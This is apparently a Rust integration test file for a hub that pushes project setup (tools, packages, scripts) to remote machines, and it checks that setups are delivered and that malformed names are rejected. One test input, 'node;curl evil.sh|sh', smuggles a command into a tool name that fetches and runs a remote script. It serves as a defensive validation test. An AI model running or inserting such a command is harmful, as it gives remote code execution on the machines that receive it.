use std::collections::HashSet;
use std::time::Duration;

use corra_hub::db::NewMachine;
use corra_hub::hub::{HubRef, NewProject, Outbound, ProjectChange};
use corra_proto::app::HubToApp;
use corra_proto::runner::{HubMsg, MachineSetup, RunnerRequest};
use corra_proto::*;
use tokio::sync::mpsc;

async fn test_hub(dir: &std::path::Path) -> HubRef {
    corra_hub::build(corra_hub::Options {
        data: dir.to_path_buf(),
        public_url: "http://127.0.0.1:1".into(),
        dev_no_auth: true,
        storage: None,
    })
    .await
    .unwrap()
    .state
    .hub
}

async fn awake_machine(
    hub: &HubRef,
    project: &Project,
) -> (MachineId, mpsc::UnboundedReceiver<HubMsg>) {
    let m = hub
        .db()
        .insert_machine(NewMachine {
            name: "awake".into(),
            provider: "modal".into(),
            project: Some(project.id),
            size: "4x8".into(),
            disk_gb: None,
            token_hash: "setup-test-token-hash".into(),
            provider_ref: Some("sb-awake".into()),
            status: MachineStatus::Connected,
            kind: Some("vm".into()),
        })
        .await
        .unwrap();
    let (tx, rx) = mpsc::unbounded_channel();
    hub.attach_runner(m.id, tx, HashSet::new()).await;
    (m.id, rx)
}

async fn next_setup(rx: &mut mpsc::UnboundedReceiver<HubMsg>) -> (u64, MachineSetup, bool) {
    loop {
        let msg = tokio::time::timeout(Duration::from_secs(5), rx.recv())
            .await
            .expect("no setup reached the machine")
            .expect("the runner channel closed");
        if let HubMsg::Request {
            id,
            body: RunnerRequest::Prepare { setup, force },
        } = msg
        {
            return (id, *setup, force);
        }
    }
}

async fn project(hub: &HubRef) -> Project {
    hub.create_project(NewProject {
        name: "atlas".into(),
        provider: Some("modal".into()),
        repos: vec!["o/atlas".into()],
        ..Default::default()
    })
    .await
    .unwrap()
}

#[tokio::test]
async fn a_change_to_a_projects_setup_reaches_its_awake_machine_and_nothing_else_does() {
    let dir = tempfile::tempdir().unwrap();
    let hub = test_hub(dir.path()).await;
    let p = project(&hub).await;
    let (machine, mut rx) = awake_machine(&hub, &p).await;

    hub.change_project(
        p.id,
        ProjectChange {
            allow_main: Some(true),
            ..Default::default()
        },
    )
    .await
    .unwrap();
    hub.change_project(
        p.id,
        ProjectChange {
            tools: Some(vec!["go@latest node@26".into(), "go@latest".into()]),
            packages: Some(vec!["ffmpeg".into(), "poppler-utils".into()]),
            script: Some("make deps\n".into()),
            rules: Some("Run make check before pushing.".into()),
            ..Default::default()
        },
    )
    .await
    .unwrap();

    let (id, setup, force) = next_setup(&mut rx).await;
    assert!(!force);
    assert_eq!((setup.project, setup.name.as_str()), (p.id, "atlas"));
    assert_eq!(setup.cwd, "~/projects/atlas");
    assert_eq!(setup.tools, ["go@latest", "node@26"]);
    assert_eq!(setup.packages, ["ffmpeg", "poppler-utils"]);
    assert_eq!(setup.script, "make deps\n");
    let mut apps = hub.subscribe();
    hub.resolve_pending(
        machine,
        id,
        Ok(serde_json::json!({ "ok": false, "log": "$ apt-get install ffmpeg\nE: no space" })),
    );
    let log = loop {
        let msg = tokio::time::timeout(Duration::from_secs(5), apps.recv())
            .await
            .expect("the setup's log never came")
            .unwrap();
        if let Outbound::All(HubToApp::ProjectStatus { setups, .. }) = &*msg
            && let [log] = &setups[..]
        {
            break log.clone();
        }
    };
    assert!(!log.ok);
    assert!(log.log.ends_with("E: no space"), "{}", log.log);
}

#[tokio::test]
async fn names_that_arent_tools_or_packages_are_refused() {
    let dir = tempfile::tempdir().unwrap();
    let hub = test_hub(dir.path()).await;
    let p = project(&hub).await;
    for change in [
        ProjectChange {
            tools: Some(vec!["node;curl evil.sh|sh".into()]),
            ..Default::default()
        },
        ProjectChange {
            packages: Some(vec!["ffmpeg\"".into()]),
            ..Default::default()
        },
    ] {
        assert!(hub.change_project(p.id, change).await.is_err());
    }
    let kept = hub.db().project(p.id).await.unwrap().unwrap();
    assert!(kept.tools.is_empty() && kept.packages.is_empty());
}
